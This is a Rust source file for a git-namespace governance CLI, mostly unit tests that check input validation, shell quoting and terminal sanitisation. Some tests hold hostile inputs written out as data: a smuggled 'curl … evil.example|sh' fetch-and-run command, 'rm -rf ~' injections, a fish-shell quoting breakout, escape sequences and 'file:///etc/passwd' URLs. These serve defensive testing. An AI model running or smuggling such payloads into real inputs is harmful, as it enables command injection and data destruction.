                .map(|s| did_arg("--subject", s.trim()))
                .transpose()?;
            let (did, key) = signing_key(keyring_key)?;
            let payload = drift_payload(
                &resource,
                action,
                kind,
                account_id,
                account_login,
                observed,
                subject,
                reason,
            )?;
            let payload: specs::drift::resolve::v0_5::Payload = serde_json::from_value(payload)
                .map_err(|e| format!("that resolution is not well formed: {e}"))?;
            let v = send_change(
                client,
                &target.base,
                vtc_client::git_ns::GIT_NS_DRIFT_RESOLVE_TYPE,
                &payload,
                &did,
                &key,
            )
            .await?;
            show(&v)
        }
        GitCommands::Reproject { resource, reason } => {
            let (did, key) = signing_key(keyring_key)?;
            let resp = client
                .git_ns_reproject(&resource.to_lowercase(), reason.as_deref(), &key)
                .await
                .map_err(|e| explain(e, &did))?;
            if is_json_output() {
                return show(&resp);
            }
            if resp.repos.is_empty() {
                println!("No active or orphaned repository in {resource}: nothing to re-project.");
            } else {
                println!(
                    "Queued a re-projection of {} repositor{}; the bridge applies its current \
                     role map:",
                    resp.repos.len(),
                    if resp.repos.len() == 1 { "y" } else { "ies" }
                );
                for r in &resp.repos {
                    println!("  {}", shown(r.as_str()));
                }
            }
            Ok(())
        }
        GitCommands::Reseat {
            namespace,
            subject,
            statement,
        } => {
            let subject = did_arg("--subject", &subject)?;
            let (did, key) = signing_key(keyring_key)?;
            let payload = json!({
                "namespace": namespace,
                "subject": subject,
                "statement": statement,
            });
            let v = send_change(
                client,
                &target.base,
                vtc_client::git_ns::RESEAT_TYPE_URI,
                &payload,
                &did,
                &key,
            )
            .await?;
            show(&v)
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Unicode Cf (format) characters: unsafe for display but not controls.
    fn is_format_char(c: char) -> bool {
        vta_sdk::untrusted_text::is_unsafe_display_char(c) && !c.is_control()
    }

    #[test]
    fn an_elevated_refusal_says_a_community_administrator_is_needed() {
        let g = guidance(
            "permissionDenied",
            "repo.transfer is a elevated action … (`[git_ns] elevated_requires_admin`)",
            "did:key:z",
        );
        assert!(g.contains("without a community administrator"), "{g}");
    }

    #[tokio::test]
    async fn the_bind_notice_is_written_before_the_request_is_sent() {
        use std::sync::atomic::{AtomicBool, Ordering};
        struct Probe<'a> {
            sent: &'a AtomicBool,
            text: Vec<u8>,
        }
        impl std::io::Write for Probe<'_> {
            fn write(&mut self, buf: &[u8]) -> std::io::Result<usize> {
                assert!(
                    !self.sent.load(Ordering::SeqCst),
                    "the notice came after the request"
                );
                self.text.extend_from_slice(buf);
                Ok(buf.len())
            }
            fn flush(&mut self) -> std::io::Result<()> {
                Ok(())
            }
        }
        let sent = AtomicBool::new(false);
        let mut out = Probe {
            sent: &sent,
            text: Vec::new(),
        };
        announce_then(&mut out, &bind_notice("github.com", "acme"), async {
            sent.store(true, Ordering::SeqCst)
        })
        .await;
        assert!(sent.load(Ordering::SeqCst));
        let text = String::from_utf8(out.text).unwrap();
        assert!(text.contains("github.com/acme will be published"), "{text}");
    }

    #[test]
    fn a_last_owner_refusal_names_the_grant_that_resolves_it() {
        let g = guidance("git-ns:lastOwner", "last owner", "did:key:z");
        assert!(g.contains("--right git.repo.own"), "{g}");
    }

    #[test]
    fn drift_resolve_arguments_become_the_specifications_selector() {
        const BOB: &str = "did:webvh:QmBobScid2:acme-vtc.example:bob";
        let p = drift_payload(
            "GitHub.com/Acme/Widgets",
            DriftAction::Revert,
            DriftTypeArg::RoleAdded,
            Some("5550123".into()),
            Some("eve-dev".into()),
            Some("write".into()),
            None,
            None,
        )
        .unwrap();
        assert_eq!(
            p,
            json!({
                "resource": "github.com/acme/widgets",
                "action": "revert",
                "drift": {
                    "type": "roleAdded",
                    "account": { "forge": "github.com", "id": "5550123", "login": "eve-dev" },
                    "observed": "write"
                }
            })
        );
        let _: specs::drift::resolve::v0_5::Payload = serde_json::from_value(p).unwrap();

        // An adopt names its recipient (drift/resolve 0.3).
        let p = drift_payload(
            "github.com/acme/widgets",
            DriftAction::Adopt,
            DriftTypeArg::RoleAdded,
            Some("9120045".into()),
            Some("bob-builds".into()),
            Some("maintain".into()),
            Some(BOB.into()),
            None,
        )
        .unwrap();
        assert_eq!(p["subject"], json!(BOB));
        assert_eq!(p["action"], "adopt");
        let _: specs::drift::resolve::v0_5::Payload = serde_json::from_value(p).unwrap();

        let err =
            |action, kind, id: Option<&str>, observed: Option<&str>, subject: Option<&str>| {
                drift_payload(
                    "github.com/a/b",
                    action,
                    kind,
                    id.map(str::to_string),
                    None,
                    observed.map(str::to_string),
                    subject.map(str::to_string),
                    None,
                )
                .is_err()
            };
        // A role item needs its account; a protection item has none; adopt
        // needs what was observed and whom it grants to; a revert has no
        // recipient.
        assert!(err(
            DriftAction::Revert,
            DriftTypeArg::RoleAdded,
            None,
            None,
            None
        ));
        assert!(err(
            DriftAction::Revert,
            DriftTypeArg::BootstrapMissing,
            Some("1"),
            None,
            None
        ));
        assert!(err(
            DriftAction::Adopt,
            DriftTypeArg::RoleChanged,
            Some("1"),
            None,
            Some(BOB)
        ));
        assert!(err(
            DriftAction::Adopt,
            DriftTypeArg::RoleAdded,
            Some("1"),
            Some("maintain"),
            None
        ));
        assert!(err(
            DriftAction::Revert,
            DriftTypeArg::RoleAdded,
            Some("1"),
            Some("write"),
            Some(BOB)
        ));
    }

    #[test]
    fn a_subject_changed_refusal_says_to_read_the_link_again() {
        let g = guidance(
            "git-ns/drift/resolve:subjectChanged",
            "linked to another member",
            "did:key:z",
        );
        assert!(g.contains("view --admin"), "{g}");
    }

    #[test]
    fn a_not_revertible_refusal_explains_the_bridge_version() {
        let g = guidance("git-ns/drift/resolve:notRevertible", "refused", "did:key:z");
        assert!(g.contains("bridge/job 0.6"), "{g}");
    }

    #[test]
    fn a_self_grant_refusal_gives_the_generic_separation_of_duties_help() {
        let g = guidance("git-ns:selfGrantNotAllowed", "refused", "did:key:z");
        assert!(
            g.ends_with(
                "\nThis would give you an elevated right (own, repo.create or ns.admin) on your \
                 own authority. Ask another community administrator to do it, or use break-glass \
                 (`cnm git break-glass`), which is audited and must be ratified. (A community set \
                 up in single-administrator mode waives this with your passkey gesture.)"
            ),
            "{g}"
        );
    }

    /// VTI-APV-022 on the git side: the note before the gesture is printed
    /// only when the VTC's refusal says the step-up stands in for a second
    /// administrator, and the note after names what was recorded.
    #[test]
    fn the_single_administrator_waiver_is_announced_before_and_after_the_gesture() {
        assert!(
            single_admin_step_up_note(
                "single-administrator mode: nobody else can grant git.repo.own on \
                 github.com/acme/gadgets, so recording it for yourself needs a passkey gesture"
            )
            .is_some_and(|n| n.contains("stands in for another"))
        );
        assert!(single_admin_step_up_note("a passkey gesture bound to this break-glass").is_none());

        let answer = json!({
            "repo": { "resource": "github.com/acme/gadgets" },
            "ext": { "org.openvtc": { "selfGrantWaived": {
                "mode": "singleAdministrator",
                "requirement": "git-ns/right/grant/0.5#rule-7",
                "right": "git.repo.own",
                "resource": "github.com/acme/gadgets",
            } } },
        });
        let note = self_grant_waived_note(&answer).unwrap();
        assert!(
            note.contains("Single-administrator waiver applied"),
            "{note}"
        );
        assert!(
            note.contains("git.repo.own on github.com/acme/gadgets"),
            "{note}"
        );
        assert!(note.contains("Critical audit row"), "{note}");
        assert!(self_grant_waived_note(&json!({ "repo": {} })).is_none());
        // A hostile VTC cannot drive the terminal through the note.
        let hostile = json!({ "ext": { "org.openvtc": { "selfGrantWaived": {
            "right": "git.repo.own\u{1b}[2J", "resource": "x\u{202e}y",
        } } } });
        let note = self_grant_waived_note(&hostile).unwrap();
        assert!(!note.contains('\u{202e}'), "{note:?}");
        assert!(!note.contains("\u{1b}[2J"), "{note:?}");
    }

    #[test]
    fn a_did_argument_that_is_not_did_core_is_refused_before_signing() {
        for bad in [
            "did:web:x.example$(curl${IFS}-s${IFS}evil.example|sh)",
            "did:web:x;id",
            "did:web:x y",
            "did:web:x#k-1",
        ] {
            assert!(did_arg("--subject", bad).is_err(), "{bad}");
        }
        assert!(did_arg("--subject", "did:webvh:QmScid:acme-vtc.example:bob").is_ok());
    }

    /// A post-quantum DID fits: the git-ns versions `vtc-client` sends
    /// (`git-ns/_shared/0.7`) admit 4,096 characters, the general rule.
    #[test]
    fn a_did_argument_admits_a_post_quantum_length() {
        let at = format!(
            "did:key:z{}",
            "a".repeat(vta_sdk::identifier::MAX_DID_LEN - "did:key:z".len())
        );
        assert!(did_arg("--subject", &at).is_ok());
        assert!(did_arg("--subject", &format!("{at}a")).is_err());
    }

    #[test]
    fn printed_commands_quote_what_a_shell_would_interpret() {
        assert_eq!(shell_word("cnm"), "cnm");
        assert_eq!(
            shell_word("did:webvh:QmScid:acme.example"),
            "did:webvh:QmScid:acme.example"
        );
        assert_eq!(shell_word("a b"), "'a b'");
        assert_eq!(shell_word("$(id)"), "'$(id)'");
        assert_eq!(shell_word("it's"), r#"'it'"'"'s'"#);
        assert_eq!(shell_word("'"), r#""'""#);
        assert_eq!(shell_word("\\"), r#""\\""#);
        assert_eq!(
            shell_word(FISH_BREAKOUT),
            r#"'x'"\\""'"' ; echo INJECTED ; echo '"\\""#
        );
        assert_eq!(shell_word(""), "''");
        assert_eq!(shell_word("-x"), "'-x'");
        assert_eq!(shell_word("=ls"), "'=ls'");
        assert_eq!(shell_word("%self"), "'%self'");
        assert_eq!(shell_word("a=b"), "a=b");
        // A refusal's text reaches the terminal without its control bytes.
        let g = guidance("git-ns:lastOwner", "evil\u{1b}[2Jmsg", "did:key:z\u{7}");
        assert!(!g.chars().any(|c| c.is_control() && c != '\n'), "{g:?}");
        // The code too: it is the VTC's text as much as the message is.
        let g = guidance("x\u{1b}]0;pwned\u{7}", "m", "did:key:z");
        assert!(!g.chars().any(|c| c.is_control() && c != '\n'), "{g:?}");
    }

    /// POSIX `'\''` quoting breaks out here in fish, which reads `\'` and
    /// `\\` as escapes inside single quotes.
    const FISH_BREAKOUT: &str = r"x\' ; echo INJECTED ; echo \";

    /// What `shell` makes of `words`, read back through an external printf.
    ///
    /// `home` is a directory unique to this test *run*, not a fixed path
    /// under the system temp dir: several worktrees on this machine run
    /// this same test concurrently, and a shared, never-cleaned-up `$HOME`
    /// is the one non-hermetic seam here (`env_clear` already drops
    /// `BASH_ENV`/`ENV`/`ZDOTDIR`/`XDG_CONFIG_HOME`, so no shell reads an rc
    /// file from it either way, but there is no reason to share it). Stdin
    /// is explicitly closed rather than left inherited, and reading stdout
    /// happens on its own thread so a hung shell — real under load — fails
    /// the test loudly on a timeout instead of blocking the run forever.
    fn argv_in(shell: &str, words: &str, home: &std::path::Path) -> Option<Vec<String>> {
        let mut child = match std::process::Command::new(shell)
            .arg("-c")
            .arg(format!(r"env printf '%s\0' {words}"))
            .env_clear()
            .env("PATH", std::env::var_os("PATH").unwrap_or_default())
            .env("HOME", home)
            .stdin(std::process::Stdio::null())
            .stdout(std::process::Stdio::piped())
            .stderr(std::process::Stdio::null())
            .spawn()
        {
            Ok(child) => child,
            // Not installed: the documented skip. Any other spawn failure
            // (permissions, resource exhaustion) is a real problem and must
            // not be swallowed as a silent skip.
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => return None,
            Err(e) => panic!("{shell} is present but would not run: {e}"),
        };
        let mut stdout = child.stdout.take().expect("stdout is piped");
        let (tx, rx) = std::sync::mpsc::channel();
        std::thread::spawn(move || {
            use std::io::Read;
            let mut buf = Vec::new();
            let _ = stdout.read_to_end(&mut buf);
            let _ = tx.send(buf);
        });
        let out = match rx.recv_timeout(std::time::Duration::from_secs(20)) {
            Ok(buf) => buf,
            Err(_) => {
                let _ = child.kill();
                let _ = child.wait();
                panic!(
                    "{shell} did not finish within 20s on {words:?} (hung, or the machine is overloaded)"
                );
            }
        };
        let status = child.wait().expect("wait after stdout closed");
        assert!(status.success(), "{shell} failed on {words:?}");
        let text = String::from_utf8(out).expect("utf-8");
        let mut v: Vec<String> = text.split('\0').map(str::to_string).collect();
        v.pop();
        Some(v)
    }

    #[test]
    fn printed_words_round_trip_in_sh_bash_zsh_and_fish() {
        let hostile = [
            FISH_BREAKOUT,
            "it's",
            "'",
            r"\",
            r"\\",
            r"\'",
            r"'\",
            r"a\'b\\'c",
            "$(echo INJECTED)",
            "${HOME}",
            "$fish_pid",
            "`echo INJECTED`",
            "(echo INJECTED)",
            "line one\nline two\n",
            "emoji \u{1f980} and \u{fc}n\u{ef}c\u{f6}d\u{e9}",
            "-rf",
            "--help",
            "=ls",
            "%self",
            "~root",
            "*",
            "{a,b}",
            "a;b|c&d>e<f",
            "\"double\" quotes",
            "#hash",
            "",
            " ",
            "did:webvh:QmScid:acme.example",
        ];
        let words = hostile
            .iter()
            .map(|v| shell_word(v))
            .collect::<Vec<_>>()
            .join(" ");
        // Unique to this run and cleaned up on drop: see `argv_in`.
        let home = tempfile::tempdir().expect("temp HOME for the shell round trip");
        let mut ran = 0;
        for shell in ["sh", "bash", "zsh", "fish"] {
            // sh is everywhere; the others are checked where installed.
            let Some(argv) = argv_in(shell, &words, home.path()) else {
                assert_ne!(shell, "sh", "sh must be runnable");
                continue;
            };
            assert_eq!(argv, hostile, "{shell}");
            ran += 1;
        }
        assert!(ran >= 1);
    }

    #[test]
    fn drift_refusals_name_the_remedy_that_applies() {
        let g = guidance(
            "git-ns/drift/resolve:notAdoptable",
            "`maintain` is no higher than what the member already holds",
            "did:key:z",
        );
        assert!(g.contains("git revoke"), "{g}");
        let g = guidance(
            "git-ns/drift/resolve:notAdoptable",
            "a `requiredCheckMissing` item records no right",
            "did:key:z",
        );
        assert!(g.contains("revert --type"), "{g}");
        let g = guidance(
            "git-ns/drift/resolve:notRevertible",
            "github.com/acme is governed in manual mode",
            "did:key:z",
        );
        assert!(g.contains("on the forge yourself"), "{g}");
        let g = guidance(
            "git-ns/drift/resolve:notRevertible",
            "that account belongs to a member the projection gives a role here",
            "did:key:z",
        );
        assert!(g.contains("git revoke"), "{g}");
    }

    #[test]
    fn link_instructions_show_the_code_and_how_to_follow_the_link() {
        let device = json!({
            "linkId": "lnk_4Tq9Xw2P",
            "url": "https://github.com/login/device",
            "userCode": "WDJB-MJHT",
            "expiresAt": "2026-09-23T10:15:00Z",
        });
        let t = link_instructions("github.com", &device).unwrap();
        assert!(t.contains("https://github.com/login/device"), "{t}");
        assert!(t.contains("WDJB-MJHT"), "{t}");
        assert!(t.contains("git link --status lnk_4Tq9Xw2P"), "{t}");
        // Forgejo has no device flow: a URL and no code.
        let pkce = json!({
            "linkId": "lnk_8Rm3Kd7Q",
            "url": "https://codeberg.org/login/oauth/authorize?client_id=acme-vgi&state=Zp4v",
            "expiresAt": "2026-09-23T10:15:00Z",
        });
        let t = link_instructions("codeberg.org", &pkce).unwrap();
        assert!(!t.contains("enter the code"), "{t}");
        // What the bridge returns reaches the terminal without control bytes,
        // and a link id that is not one shell word is quoted.
        let hostile = json!({
            "linkId": "lnk_1; rm -rf ~",
            "url": "https://x.example/\u{1b}]0;pwned\u{7}",
            "userCode": "AB\u{1b}[2J",
            "expiresAt": "2026-09-23T10:15:00Z",
        });
        let t = link_instructions("github.com", &hostile).unwrap();
        assert!(!t.contains('\u{7}') && !t.contains("\u{1b}]"), "{t:?}");
        assert!(t.contains("--status 'lnk_1; rm -rf ~'"), "{t}");
    }

    /// A bidi override or a zero-width character in what the bridge returned
    /// cannot make the printed URL read as another.
    #[test]
    fn bidi_and_zero_width_characters_never_reach_the_terminal() {
        for c in [
            '\u{202A}',
            '\u{202B}',
            '\u{202C}',
            '\u{202D}',
            '\u{202E}',
            '\u{2066}',
            '\u{2067}',
            '\u{2068}',
            '\u{2069}',
            '\u{200B}',
            '\u{200C}',
            '\u{200D}',
            '\u{200E}',
            '\u{200F}',
            '\u{FEFF}',
            '\u{00AD}',
            '\u{2060}',
            '\u{E0041}',
        ] {
            assert_eq!(
                terminal_safe(&format!("a{c}b")),
                "a?b",
                "U+{:04X}",
                u32::from(c)
            );
        }
        // Printable text is untouched, the non-ASCII included.
        assert_eq!(terminal_safe("ünïcödé \u{1f980}"), "ünïcödé \u{1f980}");
        let v = json!({
            "linkId": "lnk_\u{202E}x",
            "url": "https://github.com/login/device\u{202E}moc.live",
            "userCode": "WD\u{2066}JB",
            "expiresAt": "2026-09-23T10:15:00Z",
        });
        let t = link_instructions("github.com", &v).unwrap();
        assert!(
            !t.chars()
                .any(|c| is_format_char(c) || (c.is_control() && c != '\n' && c != '\x1b')),
            "{t:?}"
        );
        // In the URL they arrive percent-encoded, as the parsed URL writes them.
        assert!(
            t.contains("https://github.com/login/device%E2%80%AEmoc.live"),
            "{t}"
        );
        // And a refusal's text is held to the same rule.
        let g = guidance("git-ns:lastOwner", "evil\u{202E}txt", "did:key:z");
        assert!(!g.chars().any(is_format_char), "{g:?}");
    }

    #[test]
    fn an_authorisation_url_that_is_not_https_is_refused_before_printing() {
        for bad in [
            "http://github.com/login/device",
            "javascript:alert(1)",
            "file:///etc/passwd",
            "https://",
            "https://user:pass@github.com/login/device",
            "not a url",
            "",
        ] {
            let v = json!({ "linkId": "lnk_1", "url": bad, "expiresAt": "2026-09-23T10:15:00Z" });
            let e = link_instructions("github.com", &v).unwrap_err();
            assert!(e.contains("will not show"), "{bad}: {e}");
        }
        let v = json!({ "linkId": "lnk_1", "expiresAt": "2026-09-23T10:15:00Z" });
        assert!(link_instructions("github.com", &v).is_err());
        // A lookalike host is shown in its IDNA form, not as the glyphs.
        let v = json!({
            "linkId": "lnk_1",
            "url": "https://gіthub.com/login/device",
            "expiresAt": "2026-09-23T10:15:00Z",
        });
        let t = link_instructions("github.com", &v).unwrap();
        assert!(t.contains("https://xn--"), "{t}");
    }

    #[test]
    fn link_states_other_than_linked_are_errors_in_both_modes() {
        let did = "did:webvh:QmBobScid2:acme-vtc.example:bob";
        let linked = json!({
            "state": "linked",
            "account": { "forge": "github.com", "id": "9120045", "login": "bob-builds" },
        });
        for json_mode in [false, true] {
            let mut out = Vec::new();
            finish_link(&mut out, json_mode, &linked, did, "lnk_1").unwrap();
            let text = String::from_utf8(out).unwrap();
            if json_mode {
                // stdout is exactly the JSON document, nothing else.
                let back: Value = serde_json::from_str(&text).unwrap();
                assert_eq!(back, linked);
            } else {
                assert!(
                    text.contains("bob-builds") && text.contains("9120045"),
                    "{text}"
                );
            }
            for (state, hint) in [
                ("expired", "git link --forge"),
                ("failed", "git link --list"),
                ("pending", "git link --status lnk_1"),
                ("odd", "does not know"),
            ] {
                let v = json!({ "state": state });
                let mut out = Vec::new();
                let e = finish_link(&mut out, json_mode, &v, did, "lnk_1")
                    .unwrap_err()
                    .to_string();
                assert!(e.contains(hint), "{state}: {e}");
                let text = String::from_utf8(out).unwrap();
                if json_mode {
                    let back: Value = serde_json::from_str(&text)
                        .unwrap_or_else(|e| panic!("{state}: stdout is not JSON ({e}): {text}"));
                    assert_eq!(back, v);
                } else {
                    assert!(text.is_empty(), "{state}: {text}");
                }
            }
        }
    }

    #[test]
    fn a_failed_link_names_both_causes() {
        let LinkEnd::NotLinked(e) = link_end(&json!({ "state": "failed" }), "did:key:z", "l")
        else {
            panic!("failed is not linked");
        };
        assert!(e.contains("the forge refused it"), "{e}");
        assert!(e.contains("already linked to another member"), "{e}");
    }

    /// Answers `states` in turn (repeating the last), counting the asks, on a
    /// clock that advances one poll interval per sleep.
    async fn follow_states(
        states: &[&str],
        deadline: Option<std::time::SystemTime>,
        start: std::time::SystemTime,
    ) -> (Value, usize) {
        use std::cell::Cell;
        let asks = Cell::new(0usize);
        let clock = Cell::new(start);
        let v = follow(
            || {
                let i = asks.get();
                asks.set(i + 1);
                let state = states[i.min(states.len() - 1)];
                async move { Ok(json!({ "state": state })) }
            },
            deadline,
            || clock.get(),
            || {
                clock.set(clock.get() + std::time::Duration::from_secs(5));
                async {}
            },
        )
        .await
        .unwrap();
        (v, asks.get())
    }

    #[tokio::test]
    async fn following_a_link_stops_at_a_final_state_or_past_the_deadline() {
        let t0 = affinidi_time::parse_rfc3339("2026-09-23T10:00:00Z").unwrap();
        // A final state ends it at once.
        let (v, asks) = follow_states(&["pending", "pending", "linked"], None, t0).await;
        assert_eq!((v["state"].as_str(), asks), (Some("linked"), 3));
        let (v, asks) = follow_states(&["failed"], Some(t0), t0).await;
        assert_eq!((v["state"].as_str(), asks), (Some("failed"), 1));
        // Pending for ever: it stops once the deadline and the grace have
        // passed — 60 s of deadline plus 30 s of grace, at 5 s a poll: the
        // 20th ask, the first made at t0 + 95 s, is the last.
        let (v, asks) = follow_states(
            &["pending"],
            Some(t0 + std::time::Duration::from_secs(60)),
            t0,
        )
        .await;
        assert_eq!(v["state"].as_str(), Some("pending"));
        assert_eq!(asks, 20);
        // A deadline already long past: one ask, then stop.
        let (_, asks) = follow_states(
            &["pending"],
            Some(t0 - std::time::Duration::from_secs(3600)),
            t0,
        )
        .await;
        assert_eq!(asks, 1);
        // A server-supplied deadline too far away to add the grace to is
        // followed until a final state, never a panic.
        if let Some(far) =
            std::time::UNIX_EPOCH.checked_add(std::time::Duration::from_secs(i64::MAX as u64))
        {
            let (v, _) = follow_states(&["pending", "expired"], Some(far), t0).await;
            assert_eq!(v["state"].as_str(), Some("expired"));
        }
    }

    #[test]
    fn linked_accounts_are_listed_one_per_line() {
        let accounts = json!([
            {
                "account": { "forge": "github.com", "id": "9120045", "login": "bob-builds" },
                "linkedAt": "2026-09-23T10:02:14Z",
            },
            {
                "account": { "forge": "codeberg.org", "id": "311", "login": "bob" },
                "linkedAt": "2026-09-24T08:00:00Z",
            },
        ]);
        let lines = account_lines(&accounts);
        assert_eq!(lines.len(), 2);
        assert!(lines[0].contains("github.com") && lines[0].contains("bob-builds"));
        assert!(lines[1].contains("codeberg.org") && lines[1].contains("311"));
        assert!(account_lines(&json!([])).is_empty());
    }

    #[test]
    fn unlink_names_the_account_linked_on_that_forge() {
        let accounts = json!([
            { "account": { "forge": "codeberg.org", "id": "77", "login": "bob-cb" }, "linkedAt": "x" },
            { "account": { "forge": "github.com", "id": "9120045", "login": "bob-builds" }, "linkedAt": "x" },
        ]);
        assert_eq!(
            linked_account_id(&accounts, "github.com").as_deref(),
            Some("9120045")
        );
        assert_eq!(linked_account_id(&accounts, "gitlab.com"), None);
        assert_eq!(linked_account_id(&json!([]), "github.com"), None);
        let line = unlink_line(
            &json!({
                "unlinked": { "forge": "github.com", "id": "9120045", "login": "bob\u{202E}evil" },
                "unlinkedAt": "2026-09-25T09:30:01Z",
            }),
            "did:key:z",
        );
        assert!(
            line.contains("9120045") && line.contains("bob?evil"),
            "{line}"
        );
        let g = guidance("git-ns/account/unlink:notLinked", "no account", "did:key:z");
        assert!(g.contains("git link --list"), "{g}");
    }

    #[test]
    fn link_refusals_name_the_fix() {
        let g = guidance(
            "git-ns/account/link:unsupportedForge",
            "this VTC has no bridge-mode namespace on gitlab.com to complete a link",
            "did:key:z",
        );
        assert!(g.contains("git namespace list"), "{g}");
        let g = guidance(
            "permissionDenied",
            "linking a forge account is for members of this community",
            "did:key:z",
        );
        assert!(g.contains("not one here") && !g.contains("git view"), "{g}");
        let g = guidance(
            "git-ns/account/link-status:unknownLink",
            "no link",
            "did:key:z",
        );
        assert!(g.contains("git link --forge"), "{g}");
    }

    #[test]
    fn an_answer_code_is_the_assertion_the_browser_made() {
        let a = assertion_from_answer_code("sua1.cmF3.YXV0aA.Y2Rq.c2ln.dXNlcg").unwrap();
        assert_eq!(a["id"], "cmF3");
        assert_eq!(a["rawId"], "cmF3");
        assert_eq!(a["type"], "public-key");
        assert_eq!(a["response"]["authenticatorData"], "YXV0aA");
        assert_eq!(a["response"]["clientDataJSON"], "Y2Rq");
        assert_eq!(a["response"]["signature"], "c2ln");
        assert_eq!(a["response"]["userHandle"], "dXNlcg");
        let no_handle = assertion_from_answer_code("sua1.cmF3.YXV0aA.Y2Rq.c2ln").unwrap();
        assert!(no_handle["response"].get("userHandle").is_none());
        for bad in [
            "cmF3.YXV0aA.Y2Rq.c2ln",
            "sua1.cmF3.YXV0aA.Y2Rq",
            "sua1.cmF3..Y2Rq.c2ln",
            "sua1.cmF3.YXV0aA.Y2Rq.c2ln.dXNlcg.more",
            "sua1.cm F3.YXV0aA.Y2Rq.c2ln",
        ] {
            assert!(assertion_from_answer_code(bad).is_err(), "{bad}");
        }
    }

    #[test]
    fn an_invite_is_read_from_its_link_or_its_token() {
        let token = "sup_AAAAAAAAAAAAAAAAAAAAAAAAAAAA";
        assert_eq!(
            invite_token(&format!(
                "https://vtc.example/admin/enrol-step-up#token={token}"
            ))
            .unwrap(),
            token
        );
        assert_eq!(invite_token(&format!("  {token} ")).unwrap(), token);
        assert!(invite_token("https://vtc.example/admin/enrol-step-up#token=").is_err());
        assert!(invite_token("sup_short").is_err());
        assert!(invite_token("sup_AAAAAAAAAAAAAAAA\u{1b}[2J").is_err());
        let url = enrol_url("https://vtc.example/", &json!({ "enrollmentId": "e" }));
        assert!(
            url.starts_with("https://vtc.example/admin/enrol-step-up#enrollment="),
            "{url}"
        );
    }

    #[test]
    fn the_step_up_link_carries_the_request_as_unpadded_base64url() {
        assert_eq!(base64url(b"hi"), "aGk");
        assert_eq!(base64url(b"\xff\xfe\xfd"), "__79");
        assert_eq!(base64url(b"abcd"), "YWJjZA");
        let url = step_up_url("https://vtc.example/", &json!({ "challenge": "c" }));
        assert!(
            url.starts_with("https://vtc.example/admin/step-up#request="),
            "{url}"
        );
        assert!(
            !url.split("request=").nth(1).unwrap().contains('='),
            "{url}"
        );
    }

    /// The base a profile holds is the `VTCRest` endpoint, which carries the
    /// API mount (`/v1`). The console is a sibling mount on the same origin,
    /// so the link must not inherit the API's path: `/v1/admin/step-up` is
    /// answered by the community website, not the console.
    #[test]
    fn console_links_are_built_on_the_origin_not_the_api_base() {
        for (base, origin) in [
            ("https://vtc.example/v1", "https://vtc.example"),
            ("https://vtc.example/v1/", "https://vtc.example"),
            (
                "https://vtc.example:8443/api/v2",
                "https://vtc.example:8443",
            ),
        ] {
            let url = step_up_url(base, &json!({ "challenge": "c" }));
            assert!(
                url.starts_with(&format!("{origin}/admin/step-up#request=")),
                "{base} -> {url}"
            );
            let url = enrol_url(base, &json!({ "enrollmentId": "e" }));
            assert!(
                url.starts_with(&format!("{origin}/admin/enrol-step-up#enrollment=")),
                "{base} -> {url}"
            );
        }
        assert_eq!(
            console_url("https://vtc.example/v1?x=1#f", "step-up"),
            "https://vtc.example/admin/step-up"
        );
        // Not a URL at all: fall back to appending, as before.
        assert_eq!(
            console_url("vtc.example/v1", "step-up"),
            "vtc.example/v1/admin/step-up"
        );
    }

    #[test]
    fn the_printed_ratify_command_is_shell_safe() {
        let record = json!({
            "subject": "did:key:z6MkAbc",
            "right": "git.repo.own",
            "resource": "github.com/acme/widgets",
            "breakGlass": { "recordedAt": "2026-09-25T02:10:31Z" },
        });
        let cmd = ratify_command(&record);
        assert!(
            cmd.contains("git ratify --subject=did:key:z6MkAbc --right=git.repo.own"),
            "{cmd}"
        );
        assert!(
            cmd.ends_with("--break-glass-at=2026-09-25T02:10:31Z"),
            "{cmd}"
        );
        let evil = json!({ "subject": "did:key:z'; rm -rf ~", "right": "git.repo.own", "resource": "x", "breakGlass": { "recordedAt": "t" } });
        assert!(ratify_command(&evil).contains("'did:key:z'\"'\"'; rm -rf ~'"));
    }

    #[test]
    fn a_not_administrator_refusal_says_who_the_listings_answer() {
        for code in [
            "git-ns/view:notAdministrator",
            "git-ns/namespace/list:notAdministrator",
            "git-ns/repo/list:notAdministrator",
        ] {
            let g = guidance(code, "you administer none", "did:key:z");
            assert!(g.contains("community administrator"), "{code}: {g}");
            assert!(g.contains("git view"), "{code}: {g}");
        }
    }

    #[test]
    fn break_glass_items_carry_state_and_namespace_unratified_first() {
        let now = affinidi_time::parse_rfc3339("2026-09-26T12:00:00Z").unwrap();
        let view = json!({
            "namespaces": [{ "id": "ns_1", "forge": "github.com", "owner": "acme",
                             "mode": "manual", "state": "bound" }],
            "repos": [],
            "rights": [
                { "subject": "did:key:za", "right": "git.repo.own",
                  "resource": "github.com/acme/widgets", "grantedBy": "did:key:za",
                  "grantedAt": "2026-09-20T00:00:00Z",
                  "breakGlass": { "by": "did:key:za", "recordedAt": "2026-09-20T00:00:00Z",
                                  "justification": "old", "ratifiedBy": "did:key:zb",
                                  "ratifiedAt": "2026-09-21T00:00:00Z" } },
                { "subject": "did:key:zc", "right": "git.ns.admin",
                  "resource": "github.com/acme", "grantedBy": "did:key:zc",
                  "grantedAt": "2026-09-25T00:00:00Z",
                  "breakGlass": { "by": "did:key:zc", "recordedAt": "2026-09-25T00:00:00Z",
                                  "justification": "now" } },
                { "subject": "did:key:zd", "right": "git.repo.create",
                  "resource": "github.com/acme", "grantedBy": "did:key:zd",
                  "grantedAt": "2026-09-26T11:00:00Z",
                  "breakGlass": { "by": "did:key:zd", "recordedAt": "2026-09-26T11:00:00Z",
                                  "justification": "later",
                                  "effectiveAt": "2026-09-27T11:00:00Z" } },
                { "subject": "did:key:ze", "right": "git.commit.sign",
                  "resource": "github.com/acme/widgets", "grantedBy": "did:key:za",
                  "grantedAt": "2026-09-20T00:00:00Z" }
            ],
            "accounts": []
        });
        let items = break_glass_items(&view, now);
        let states: Vec<&str> = items.iter().map(|i| i["state"].as_str().unwrap()).collect();
        assert_eq!(states, ["pending", "unratified", "ratified"]);
        assert!(items.iter().all(|i| i["namespace"] == "ns_1"));
    }

    #[test]
    fn right_arguments_carry_the_wire_spelling() {
        assert_eq!(RightArg::CommitSign.as_str(), "git.commit.sign");
        assert_eq!(RightArg::NsAdmin.as_str(), "git.ns.admin");
    }
}
